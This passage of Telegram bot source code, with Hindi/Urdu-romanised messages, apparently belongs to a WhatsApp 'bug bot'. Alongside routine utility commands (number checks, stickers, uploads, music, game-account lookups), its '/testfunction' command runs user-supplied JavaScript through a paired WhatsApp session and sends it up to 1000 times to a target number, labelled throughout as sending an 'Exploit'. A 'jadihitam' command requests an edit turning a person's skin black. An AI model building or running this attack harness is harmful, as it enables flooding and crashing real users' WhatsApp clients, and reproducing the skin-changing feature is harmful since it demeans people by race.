    ctx.message.text.split(" ").slice(1).join(" ").trim() ||
    ctx.message.reply_to_message?.text ||
    "";

  let target = rawInput.replace(/[^0-9]/g, "");

  if (!target) {
    return ctx.reply(
      `<blockquote>ᴡᴀ sᴛᴀᴛᴜs ᴄʜᴇᴄᴋ</blockquote>\n` +
      `• ɪsᴛᴇᴍᴀᴀʟ: <code>/cekwa 6281234567890</code>\n` +
      `• ʙᴀʜʀ ᴋᴀ ɴᴜᴍʙᴇʀ: <code>/cekwa 15551234567</code>`,
      {
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
      }
    );
  }

  // Local format 08xxxx ko 628xxxx mein badlein
  if (target.startsWith("08")) {
    target = "62" + target.slice(1);
  }

  if (target.length < 8 || target.length > 15) {
    return ctx.reply(
      `<blockquote>ᴡᴀ sᴛᴀᴛᴜs ᴄʜᴇᴄᴋ</blockquote>\n` +
      `• sᴛᴀᴛᴜs: ɴᴜᴍʙᴇʀ ғᴏʀᴍᴀᴛ ᴠᴀʟɪᴅ ɴᴀʜɪ ʜᴀɪ`,
      {
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
      }
    );
  }

  const checkerSock = getCekWaSocket();

  if (!checkerSock) {
    return ctx.reply(
      `<blockquote>ᴡᴀ sᴛᴀᴛᴜs ᴄʜᴇᴄᴋ</blockquote>\n` +
      `• sᴛᴀᴛᴜs: ᴡʜᴀᴛsᴀᴘᴘ sᴇssɪᴏɴ ᴄᴏɴɴᴇᴄᴛ ɴᴀʜɪ ʜᴀɪ`,
      {
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
      }
    );
  }

  const jid = `${target}@s.whatsapp.net`;

  try {
    await ctx.sendChatAction("typing").catch(() => {});
    const statusResult = await queryWaNumberStatus(checkerSock, jid);

    if (statusResult.exists) {
      const bioText = statusResult.bio
        ? escapeHtml(statusResult.bio)
        : "ᴋᴏɪ ɴᴀʜɪ / ᴘʀɪᴠᴀᴄʏ";

      const text =
        `<blockquote>ᴡᴀ sᴛᴀᴛᴜs: sᴀғᴇ</blockquote>\n` +
        `• ɴᴜᴍʙᴇʀ: <code>${target}</code>\n` +
        `• sᴛᴀᴛᴜs: sᴀғᴇ\n` +
        `• ʙɪᴏ: ${bioText}\n` +
        `• ᴊɪᴅ: <code>${escapeHtml(statusResult.jid)}</code>`;

      return ctx.reply(text, {
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
        reply_markup: {
          inline_keyboard: [
            [{ text: "ᴡᴀ ᴄʜᴀᴛ ᴋʜᴏʟᴇɪɴ", url: `https://wa.me/${target}` }]
          ],
        },
      });
    } else {
      const text =
        `<blockquote>ᴡᴀ sᴛᴀᴛᴜs: ʙᴀɴɴᴇᴅ</blockquote>\n` +
        `• ɴᴜᴍʙᴇʀ: <code>${target}</code>\n` +
        `• sᴛᴀᴛᴜs: ʙᴀɴɴᴇᴅ`;

      return ctx.reply(text, {
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
      });
    }
  } catch (err) {
    console.error("Error /cekwa:", err);
    return ctx.reply(
      `<blockquote>ᴡᴀ sᴛᴀᴛᴜs ᴄʜᴇᴄᴋ</blockquote>\n` +
      `• sᴛᴀᴛᴜs: ʀᴇǫᴜᴇsᴛ ᴘʀᴏᴄᴇss ɴᴀʜɪ ʜᴏ sᴀᴋɪ`,
      {
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
      }
    );
  }
});


bot.command(/brat(?:\s+(.+))?$/, async (ctx) => {
    const chatId = ctx.chat.id;
    const text = ctx.match?.[1];

    if (!text) {
        return ctx.reply(
            `<blockquote>❌ ᴍɪsᴀᴀʟ :</blockquote>

<blockquote>/ʙʀᴀᴛ ʜᴇʟʟᴏ</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );
    }

    const loading = await ctx.reply(
        `<blockquote>⏳ ʙʀᴀᴛ sᴛɪᴄᴋᴇʀ ʙᴀɴ ʀᴀʜᴀ ʜᴀɪ...</blockquote>`,
        {
            parse_mode: "HTML",
            reply_parameters: { message_id: ctx.message.message_id }
        }
    );

    try {
        const url = `https://api-mininxd.vercel.app/brat?txt=${encodeURIComponent(text)}`;

        const res = await axios.get(url, {
            responseType: "arraybuffer"
        });

        const buffer = Buffer.from(res.data);

        await ctx.replyWithSticker(
            { source: buffer },
            {
                reply_parameters: { message_id: ctx.message.message_id },
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/makloenggels",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            }
        );

        await ctx.telegram.deleteMessage(
            chatId,
            loading.message_id
        );

    } catch (err) {
        console.error(
            "BRAT ERROR:",
            err.response?.status,
            err.message
        );

        try {
            await ctx.telegram.deleteMessage(
                chatId,
                loading.message_id
            );
        } catch {}

        await ctx.reply(
            `<blockquote>❌ ʙʀᴀᴛ sᴛɪᴄᴋᴇʀ ʙᴀɴᴀɴᴇ ᴍᴇɪɴ ɴᴀᴋᴀᴍɪ.</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );
    }
});


bot.command('tourl', async (ctx) => {
    const chatId = ctx.chat.id;
    const reply = ctx.message.reply_to_message;

    if (!reply || (!reply.photo && !reply.video && !reply.document)) {
        return ctx.reply(
            `<blockquote>❌ ᴘʜᴏᴛᴏ, ᴠɪᴅᴇᴏ ʏᴀ ғɪʟᴇ ᴘᴀʀ ʀᴇᴘʟʏ ᴋᴀʀᴇɪɴ : /ᴛᴏᴜʀʟ</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );
    }

    let processingMsg;
    try {
        processingMsg = await ctx.reply(
            `<blockquote>⏳ ғɪʟᴇ ᴜᴘʟᴏᴀᴅ ʜᴏ ʀᴀʜɪ ʜᴀɪ...</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );

        const fileId = reply.photo
            ? reply.photo[reply.photo.length - 1].file_id
            : (reply.video?.file_id || reply.document?.file_id);

        const file = await ctx.telegram.getFile(fileId);

        const fileUrl =
            `https://api.telegram.org/file/bot${config.BOT_TOKEN}/${file.file_path}`;

        const responseFile = await axios.get(fileUrl, {
            responseType: "arraybuffer"
        });

        const buffer = Buffer.from(responseFile.data);

        const fileName =
            file.file_path.split("/").pop() || "file";

        const form = new FormData();

        form.append(
            "files[]",
            buffer,
            fileName
        );

        const { data } = await axios.post(
            "https://uguu.se/upload.php",
            form,
            {
                headers: form.getHeaders()
            }
        );

        const finalUrl = data?.files?.[0]?.url;

        if (!finalUrl) {
            throw new Error("ᴜʀʟ ɴᴀʜɪ ᴍɪʟ sᴀᴋᴀ");
        }

        await ctx.telegram.editMessageText(
            chatId,
            processingMsg.message_id,
            undefined,
`<blockquote>✅ ᴜᴘʟᴏᴀᴅ ᴋᴀᴍʏᴀʙ!</blockquote>

<blockquote>🔗 ${finalUrl}</blockquote>`,
            {
                parse_mode: "HTML",
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "ᴄᴏᴘʏ",
                                style: "primary",
                                copy_text: {
                                    text: finalUrl
                                }
                            },
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/makloenggels",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            }
        );

    } catch (err) {
        console.error("Tourl Error:", err);

        if (processingMsg) {
            try {
                await ctx.telegram.deleteMessage(chatId, processingMsg.message_id);
            } catch {}
        }

        await ctx.reply(
            `<blockquote>❌ ɴᴀᴋᴀᴍɪ :</blockquote>

<blockquote>${err.response?.data?.error || err.message}</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );
    }
});

bot.command('play', async (ctx) => {
    const text = ctx.message.text || "";
    const query = text.replace(/^\/play@?\w*/i, "").trim();

    if (!query) {
        return ctx.reply(
            `<blockquote>⚠️ ʏᴏᴜᴛᴜʙᴇ ᴛɪᴛʟᴇ ʏᴀ ᴜʀʟ ʟɪᴋʜᴇɪɴ.</blockquote>

<blockquote>ᴍɪsᴀᴀʟ :</blockquote>

<blockquote>/ᴘʟᴀʏ ʀᴇᴡʀɪᴛᴇ ᴛʜᴇ sᴛᴀʀs</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );
    }

    const waitMsg = await ctx.reply(
        `<blockquote>🔍 ɢᴀɴᴀ ᴛᴀʟᴀsʜ ᴋɪʏᴀ ᴊᴀ ʀᴀʜᴀ ʜᴀɪ...</blockquote>`,
        {
            parse_mode: "HTML",
            reply_to_message_id: ctx.message.message_id
        }
    );

    try {
        await ctx.telegram.sendChatAction(ctx.chat.id, "upload_document");

        const apiUrl = `https://api.ikyyxd.my.id/search/ytplayv2?q=${encodeURIComponent(query)}`;
        const { data } = await axios.get(apiUrl, {
            timeout: 30000
        });

        if (!data || !data.status || !data.result) {
            return ctx.telegram.editMessageText(
                ctx.chat.id,
                waitMsg.message_id,
                undefined,
                `<blockquote>❌ ɢᴀɴᴀ ɴᴀʜɪ ᴍɪʟᴀ.</blockquote>`,
                {
                    parse_mode: "HTML"
                }
            );
        }

        const res = data.result;
        const artistName = "𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃";

        const durationMin = Math.floor((res.duration || 0) / 60);
        const durationSec = ((res.duration || 0) % 60)
            .toString()
            .padStart(2, "0");
        const durationFormatted = `${durationMin}:${durationSec}`;

        await ctx.telegram.editMessageText(
            ctx.chat.id,
            waitMsg.message_id,
            undefined,
            `<blockquote>📥 ᴀᴜᴅɪᴏ ᴅᴏᴡɴʟᴏᴀᴅ ʜᴏ ʀᴀʜᴀ ʜᴀɪ...</blockquote>`,
            {
                parse_mode: "HTML"
            }
        ).catch(() => {});

        const audioUrl = res.audio ? res.audio.url : res.url;

        const audioStream = await axios.get(audioUrl, {
            responseType: "arraybuffer",
            timeout: 60000,
            headers: {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
            }
        });

        const audioBuffer = Buffer.from(audioStream.data);

        await ctx.telegram.deleteMessage(ctx.chat.id, waitMsg.message_id).catch(() => {});

        const caption =
`<blockquote>${res.title}</blockquote>

<blockquote>${artistName}</blockquote>

<blockquote>⏱ ${durationFormatted}</blockquote>`;

        if (res.thumbnail) {
            await ctx.replyWithPhoto(res.thumbnail, {
                caption,
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id,
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "ᴠɪᴇᴡ ᴠɪᴅᴇᴏ",
                                style: "danger",
                                icon_custom_emoji_id: "5316567469702264826",
                                url: res.source || res.url
                            }
                        ],
                        [
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/makloenggels",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            }).catch(() => {});
        }

        await ctx.replyWithAudio(
            {
                source: audioBuffer,
                filename: `${res.title || "audio"}.mp3`
            },
            {
                title: res.title,
                performer: artistName,
                duration: res.duration,
                reply_to_message_id: ctx.message.message_id
            }
        );

    } catch (error) {
        console.error("Error /play command:", error.message);

        await ctx.telegram.editMessageText(
            ctx.chat.id,
            waitMsg.message_id,
            undefined,
            `<blockquote>❌ ʀᴇǫᴜᴇsᴛ ᴘʀᴏᴄᴇss ɴᴀʜɪ ʜᴏ sᴀᴋɪ.</blockquote>

<blockquote>ʙᴀᴀᴅ ᴍᴇɪɴ ᴅᴏʙᴀʀᴀ ᴛʀʏ ᴋᴀʀᴇɪɴ.</blockquote>`,
            {
                parse_mode: "HTML"
            }
        ).catch(() => {
            ctx.reply(
                `<blockquote>❌ ʀᴇǫᴜᴇsᴛ ᴘʀᴏᴄᴇss ɴᴀʜɪ ʜᴏ sᴀᴋɪ.</blockquote>`,
                {
                    parse_mode: "HTML",
                    reply_to_message_id: ctx.message.message_id
                }
            );
        });
    }
});

bot.command('jadihitam', async (ctx) => {
    try {
        const chatId = ctx.chat.id;
        const reply = ctx.message.reply_to_message;

        if (!reply || !reply.photo) {
            return ctx.reply(
                `<blockquote>❌ ᴋɪsɪ ᴘʜᴏᴛᴏ ᴘᴀʀ ʀᴇᴘʟʏ ᴋᴀʀᴇɪɴ.</blockquote>

<blockquote>ᴍɪsᴀᴀʟ :</blockquote>

<blockquote>ᴘʜᴏᴛᴏ ᴘᴀʀ ʀᴇᴘʟʏ ᴋᴀʀᴋᴇ /ᴊᴀᴅɪʜɪᴛᴀᴍ ʙʜᴇᴊᴇɪɴ</blockquote>`,
                {
                    parse_mode: "HTML",
                    reply_to_message_id: ctx.message.message_id
                }
            );
        }

        const fileId = reply.photo[reply.photo.length - 1].file_id;
        const file = await ctx.telegram.getFile(fileId);
        const fileUrl = `https://api.telegram.org/file/bot${config.BOT_TOKEN}/${file.file_path}`;

        const loading = await ctx.reply(
            `<blockquote>⏳ ᴘʜᴏᴛᴏ ᴘʀᴏᴄᴇss ʜᴏ ʀᴀʜɪ ʜᴀɪ...</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );

        const { data } = await axios.get(
            "https://api.ikyyxd.my.id/edit/nanobananav3",
            {
                params: {
                    prompt: "ubahkan kulit nya menjadi hitam",
                    url: fileUrl
                }
            }
        );

        if (!data.status) {
            return ctx.telegram.editMessageText(
                chatId,
                loading.message_id,
                undefined,
                `<blockquote>❌ ᴘʜᴏᴛᴏ ᴘʀᴏᴄᴇss ɴᴀʜɪ ʜᴏ sᴀᴋɪ.</blockquote>`,
                {
                    parse_mode: "HTML"
                }
            );
        }

        await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});

        await ctx.replyWithPhoto(data.result.result_url, {
            caption: `<blockquote>✅ ᴘʜᴏᴛᴏ ᴋᴀᴍʏᴀʙɪ sᴇ ʙᴀᴅᴀʟ ᴅɪ ɢᴀʏɪ.</blockquote>`,
            parse_mode: "HTML",
            reply_to_message_id: ctx.message.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {
                            text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                            url: "https://t.me/makloenggels",
                            style: "primary",
                            icon_custom_emoji_id: "5319301933645707826"
                        }
                    ]
                ]
            }
        });

    } catch (err) {
        await ctx.reply(
            `<blockquote>❌ ᴇʀʀᴏʀ ᴀᴀ ɢᴀʏᴀ.</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );
    }
});

bot.command('jadianime', async (ctx) => {
    try {
        const chatId = ctx.chat.id;
        const reply = ctx.message.reply_to_message;

        if (!reply || !reply.photo) {
            return ctx.reply(
                `<blockquote>❌ ᴋɪsɪ ᴘʜᴏᴛᴏ ᴘᴀʀ ʀᴇᴘʟʏ ᴋᴀʀᴇɪɴ.</blockquote>

<blockquote>ᴍɪsᴀᴀʟ :</blockquote>

<blockquote>ᴘʜᴏᴛᴏ ᴘᴀʀ ʀᴇᴘʟʏ ᴋᴀʀᴋᴇ /ᴊᴀᴅɪᴀɴɪᴍᴇ ʙʜᴇᴊᴇɪɴ</blockquote>`,
                {
                    parse_mode: "HTML",
                    reply_to_message_id: ctx.message.message_id
                }
            );
        }

        const fileId = reply.photo[reply.photo.length - 1].file_id;
        const file = await ctx.telegram.getFile(fileId);
        const fileUrl = `https://api.telegram.org/file/bot${config.BOT_TOKEN}/${file.file_path}`;

        const loading = await ctx.reply(
            `<blockquote>⏳ ᴘʜᴏᴛᴏ ᴘʀᴏᴄᴇss ʜᴏ ʀᴀʜɪ ʜᴀɪ...</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );

        const { data } = await axios.get(
            "https://api.ikyyxd.my.id/edit/nanobananav3",
            {
                params: {
                    prompt: "ubah foto ini menjadi anime",
                    url: fileUrl
                }
            }
        );

        if (!data.status) {
            return ctx.telegram.editMessageText(
                chatId,
                loading.message_id,
                undefined,
                `<blockquote>❌ ᴘʜᴏᴛᴏ ᴘʀᴏᴄᴇss ɴᴀʜɪ ʜᴏ sᴀᴋɪ.</blockquote>`,
                {
                    parse_mode: "HTML"
                }
            );
        }

        await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});

        await ctx.replyWithPhoto(data.result.result_url, {
            caption: `<blockquote>✅ ᴘʜᴏᴛᴏ ᴀɴɪᴍᴇ ᴍᴇɪɴ ʙᴀᴅᴀʟ ᴅɪ ɢᴀʏɪ.</blockquote>`,
            parse_mode: "HTML",
            reply_to_message_id: ctx.message.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {
                            text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                            url: "https://t.me/rizohacker34",
                            style: "primary",
                            icon_custom_emoji_id: "5319301933645707826"
                        }
                    ]
                ]
            }
        });

    } catch (err) {
        await ctx.reply(
            `<blockquote>❌ ᴇʀʀᴏʀ ᴀᴀ ɢᴀʏᴀ.</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );
    }
});

bot.command(['stalkff', 'epep', 'ff'], async (ctx) => {
    const chatId = ctx.chat.id;
    const text = ctx.message.text || "";
    const match = text.match(/^\/(?:stalkff|epep|ff)(?:\s+(.+))?$/i);
    const uid = match && match[1] ? match[1].trim() : "";

    if (!uid) {
        return ctx.reply(
            `<blockquote>⚠️ ғʀᴇᴇ ғɪʀᴇ ᴜɪᴅ ʟɪᴋʜᴇɪɴ.</blockquote>

<blockquote>ᴍɪsᴀᴀʟ :</blockquote>

<blockquote>/sᴛᴀʟᴋғғ 2400235763</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );
    }

    const waitMsg = await ctx.reply(
        `<blockquote>🔍 ғʀᴇᴇ ғɪʀᴇ ᴀᴄᴄᴏᴜɴᴛ ᴄʜᴇᴄᴋ ʜᴏ ʀᴀʜᴀ ʜᴀɪ...</blockquote>`,
        {
            parse_mode: "HTML",
            reply_to_message_id: ctx.message.message_id
        }
    );

    try {
        await ctx.telegram.sendChatAction(chatId, "upload_photo");

        const apiUrl = `https://api.ikyyxd.my.id/stalk/epepid?uid=${encodeURIComponent(uid)}`;
        const { data } = await axios.get(apiUrl, {
            timeout: 15000
        });

        if (!data || !data.status || !data.data) {
            return ctx.telegram.editMessageText(
                chatId,
                waitMsg.message_id,
                undefined,
                `<blockquote>❌ ᴜɪᴅ ${uid} ᴋᴀ ᴅᴀᴛᴀ ɴᴀʜɪ ᴍɪʟᴀ.</blockquote>`,
                {
                    parse_mode: "HTML"
                }
            );
        }

        const res = data.data;

        const nickname = cekakunff(res.name || "-");
        const idAcc = cekakunff(res.uid || uid);
        const level = cekakunff(res.level || "-");
        const region = cekakunff(res.region || "-");
        const likes = cekakunff(res.Likes || "-");
        const brRankPoint = cekakunff(res.br_rank_point || "-");
        const csRankPoint = cekakunff(res.cs_rank_point || "-");
        const guildName = cekakunff(res.guild_name || "-");
        const bannerImg = res.banner_image;

        await ctx.telegram.deleteMessage(chatId, waitMsg.message_id).catch(() => {});

        const captionText =
`<blockquote>🎮 sᴛᴀʟᴋ ғʀᴇᴇ ғɪʀᴇ</blockquote>

<blockquote>👤 ɴɪᴄᴋɴᴀᴍᴇ : ${nickname}</blockquote>

<blockquote>🆔 ᴜɪᴅ : ${idAcc}</blockquote>

<blockquote>🎖️ ʟᴇᴠᴇʟ : ${level}</blockquote>

<blockquote>📍 ʀᴇɢɪᴏɴ : ${region}</blockquote>

<blockquote>👍 ʟɪᴋᴇs : ${likes}</blockquote>

<blockquote>🏆 ʙʀ ᴘᴏɪɴᴛ : ${brRankPoint}</blockquote>

<blockquote>⚔️ ᴄs ᴘᴏɪɴᴛ : ${csRankPoint}</blockquote>

<blockquote>🏰 ɢᴜɪʟᴅ : ${guildName}</blockquote>`;

        if (bannerImg) {
            await ctx.replyWithPhoto(bannerImg, {
                caption: captionText,
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id,
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/makloenggels",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            }).catch(async () => {
                await ctx.reply(captionText, {
                    parse_mode: "HTML",
                    reply_to_message_id: ctx.message.message_id,
                    reply_markup: {
                        inline_keyboard: [
                            [
                                {
                                    text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                    url: "https://t.me/makloenggels",
                                    style: "primary",
                                    icon_custom_emoji_id: "5319301933645707826"
                                }
                            ]
                        ]
                    }
                });
            });
        } else {
            await ctx.reply(captionText, {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id,
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/rizohacker34",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            });
        }

    } catch (error) {
        console.error("Error /stalkff command:", error.message);

        await ctx.telegram.editMessageText(
            chatId,
            waitMsg.message_id,
            undefined,
            `<blockquote>❌ ᴀᴄᴄᴏᴜɴᴛ ᴅᴀᴛᴀ ʟᴇɴᴇ ᴍᴇɪɴ ɴᴀᴋᴀᴍɪ.</blockquote>

<blockquote>ʙᴀᴀᴅ ᴍᴇɪɴ ᴅᴏʙᴀʀᴀ ᴛʀʏ ᴋᴀʀᴇɪɴ.</blockquote>`,
            {
                parse_mode: "HTML"
            }
        ).catch(() => {});
    }
});

function toSmallCaps(text) {
    const map = {
        'a': 'ᴀ', 'b': 'ʙ', 'c': 'ᴄ', 'd': 'ᴅ', 'e': 'ᴇ', 'f': 'ғ', 'g': 'ɢ', 'h': 'ʜ', 'i': 'ɪ', 'j': 'ᴊ', 'k': 'ᴋ', 'l': 'ʟ', 'm': 'ᴍ', 'n': 'ɴ', 'o': 'ᴏ', 'p': 'ᴘ', 'q': 'ǫ', 'r': 'ʀ', 's': 'ꜱ', 't': 'ᴛ', 'u': 'ᴜ', 'v': 'ᴠ', 'w': 'ᴡ', 'x': 'x', 'y': 'ʏ', 'z': 'ᴢ',
        'A': 'ᴀ', 'B': 'ʙ', 'C': 'ᴄ', 'D': 'ᴅ', 'E': 'ᴇ', 'F': 'ғ', 'G': 'ɢ', 'H': 'ʜ', 'I': 'ɪ', 'J': 'ᴊ', 'K': 'ᴋ', 'L': 'ʟ', 'M': 'ᴍ', 'N': 'ɴ', 'O': 'ᴏ', 'P': 'ᴘ', 'Q': 'ǫ', 'R': 'ʀ', 'S': 'ꜱ', 'T': 'ᴛ', 'U': 'ᴜ', 'V': 'ᴠ', 'W': 'ᴡ', 'X': 'x', 'Y': 'ʏ', 'Z': 'ᴢ'
    };
    return text.split('').map(ch => map[ch] || ch).join('');
}

function cekakunff(str) {
    return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

// ==========================================
// TESTFUNCTION COMMAND (.js file reply support)
// ==========================================
bot.command("testfunction", checkSubscription, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

    try {
        const args = ctx.message.text.trim().split(/\s+/);
        if (args.length < 3) {
            return ctx.reply("🪧 ☇ Format: /testfunction 62××× 10 (.js file/function par reply karein)");
        }

        const q = args[1].replace(/[^0-9]/g, "");
        if (!q) {
            return ctx.reply("❌ ☇ Target number valid nahi hai.");
        }

        const jumlah = Math.max(0, Math.min(parseInt(args[2], 10) || 0, 1000));
        if (isNaN(jumlah) || jumlah <= 0) {
            return ctx.reply("❌ ☇ Count 0 se bada number hona chahiye.");
        }

        const target = `${q}@s.whatsapp.net`;
        const replyMsg = ctx.message.reply_to_message;

        if (!replyMsg) {
            return ctx.reply("❌ ☇ Baraye meharbani function text ya .js file par reply karein!");
        }

        let funcCode = "";

        // Check karein ke reply mein .js document hai ya nahi
        if (replyMsg.document) {
            const doc = replyMsg.document;
            if (!doc.file_name || !doc.file_name.endsWith(".js")) {
                return ctx.reply("❌ ☇ Reply wali file .js format mein honi chahiye!");
            }
            try {
                const fileLink = await ctx.telegram.getFileLink(doc.file_id);
                const response = await fetch(fileLink.href);
                if (!response.ok) {
                    throw new Error(`HTTP ${response.status}`);
                }
                funcCode = await response.text();
            } catch (err) {
                console.error("[testfunction] .js file parhne mein nakami:", err);
                return ctx.reply("❌ ☇ .js file download ya parhne mein nakami.");
            }
        } else if (replyMsg.text) {
            funcCode = replyMsg.text;
        } else {
            return ctx.reply("❌ ☇ Reply format valid nahi hai (code text ya .js file honi chahiye).");
        }

        // User-specific sender pehle, phir shared/global
        const sharedSock =
            (ctx.userSock) ||
            getSockForUser(ctx.from.id) ||
            (typeof global !== "undefined" && global.sharedSock) ||
            (typeof global !== "undefined" && global.sock) ||
            (typeof sock !== "undefined" ? sock : null);

        if (!sharedSock) {
            return ctx.reply("❌ ☇ Sender active ya connect nahi hai.");
        }

        const safeSock = typeof createSafeSock === "function" ? createSafeSock(sharedSock) : sharedSock;

        const match = funcCode.match(/(?:async\s+)?function\s+([a-zA-Z0-9_$]+)/);
        if (!match) {
            return ctx.reply("❌ ☇ Main function (function name / async function name) nahi mila.");
        }
        const funcName = match[1];

        // VM context ke liye export / module.exports saaf karein
        const cleanCode = funcCode
            .replace(/^\s*export\s+(default\s+)?/gm, "")
            .replace(/module\.exports\s*=\s*[\s\S]*$/m, "");

        const sandbox = {
            console,
            Buffer,
            sock: safeSock,
            target,
            sleep,
            generateWAMessageFromContent,
            generateForwardMessageContent,
            generateWAMessage,
            prepareWAMessageMedia,
            proto,
            jidDecode,
            areJidsSameUser,
            __fn: null
        };

        const vmContext = vm.createContext(sandbox);
        vm.runInContext(`${cleanCode}\n__fn = ${funcName};`, vmContext);

        if (typeof vmContext.__fn !== "function") {
            return ctx.reply(`❌ ☇ ${funcName} valid function nahi hai.`);
        }

        const processMsg = await ctx.telegram.sendPhoto(
            ctx.chat.id,
            { url: thumbnailUrl },
            {
                caption: `<blockquote>#- 𝘉 𝘜 𝘎 - 𝘚 𝘌 𝘚 𝘚 𝘐 𝘖 𝘚\n╰➤ Exploit bhejne ka process (Shared Sender)...\n\n ▢ Target: ${q}\n ▢ Progress: [ 0 / ${jumlah} ]\n ▢ Status: Process\n ▢ Type: Unknown Exploit\n</blockquote>`,
                parse_mode: "HTML",
                reply_markup: {
                    inline_keyboard: [[{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }]]
                }
            }
        );
        const processMessageId = processMsg.message_id;

        let successCount = 0;
        let failCount = 0;

        for (let i = 0; i < jumlah; i++) {
            try {
                await vmContext.__fn(safeSock, target);
                successCount++;
            } catch (err) {
                failCount++;
                console.error(`[testfunction] Loop #${i + 1} error:`, err?.message || err);
            }

            if ((i + 1) % 5 === 0 || i === jumlah - 1) {
                await ctx.telegram.editMessageCaption(
                    ctx.chat.id,
                    processMessageId,
                    undefined,
                    `<blockquote>#- 𝘉 𝘜 𝘎 - 𝘚 𝘌 𝘚 𝘚 𝘐 𝘖 𝘚\n╰➤ Exploit bhejne ka process (Shared Sender)...\n\n ▢ Target: ${q}\n ▢ Progress: [ ${i + 1} / ${jumlah} ] (OK: ${successCount} | Err: ${failCount})\n ▢ Status: Sending...\n ▢ Type: Unknown Exploit\n</blockquote>`,
                    {
                        parse_mode: "HTML",
                        reply_markup: {
                            inline_keyboard: [[{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }]]
                        }
                    }
                ).catch(() => {});
            }

            if (typeof sleep === "function") {
                await sleep(200);
            }
        }

        const finalText = `<blockquote>#- 𝘉 𝘜 𝘎 - 𝘚 𝘌 𝘚 𝘚 𝘐 𝘖 𝘚\n╰➤ Exploit mukammal (Shared Sender)...\n\n ▢ Target: ${q}\n ▢ Total Loop: ${jumlah}\n ▢ Kamyab: ${successCount} | Nakaam: ${failCount}\n ▢ Status: ${successCount > 0 ? "Success" : "Failed"}\n ▢ Type: Unknown Exploit\n</blockquote>`;

        try {
            await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, finalText, {
                parse_mode: "HTML",
                reply_markup: {
                    inline_keyboard: [[{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }]]
                }
            });
        } catch (e) {
            await ctx.replyWithPhoto({ url: thumbnailUrl }, { caption: finalText, parse_mode: "HTML" });
        }
    } catch (err) {
        console.error("[testfunction] Fatal error:", err);
        await ctx.reply(`❌ ☇ Error aaya: ${err?.message || err}`).catch(() => {});
    }
});

// ==========================================
// GROUP RESOLVER HELPER FUNCTIONS
// ==========================================
function extractGroupCode(input) {
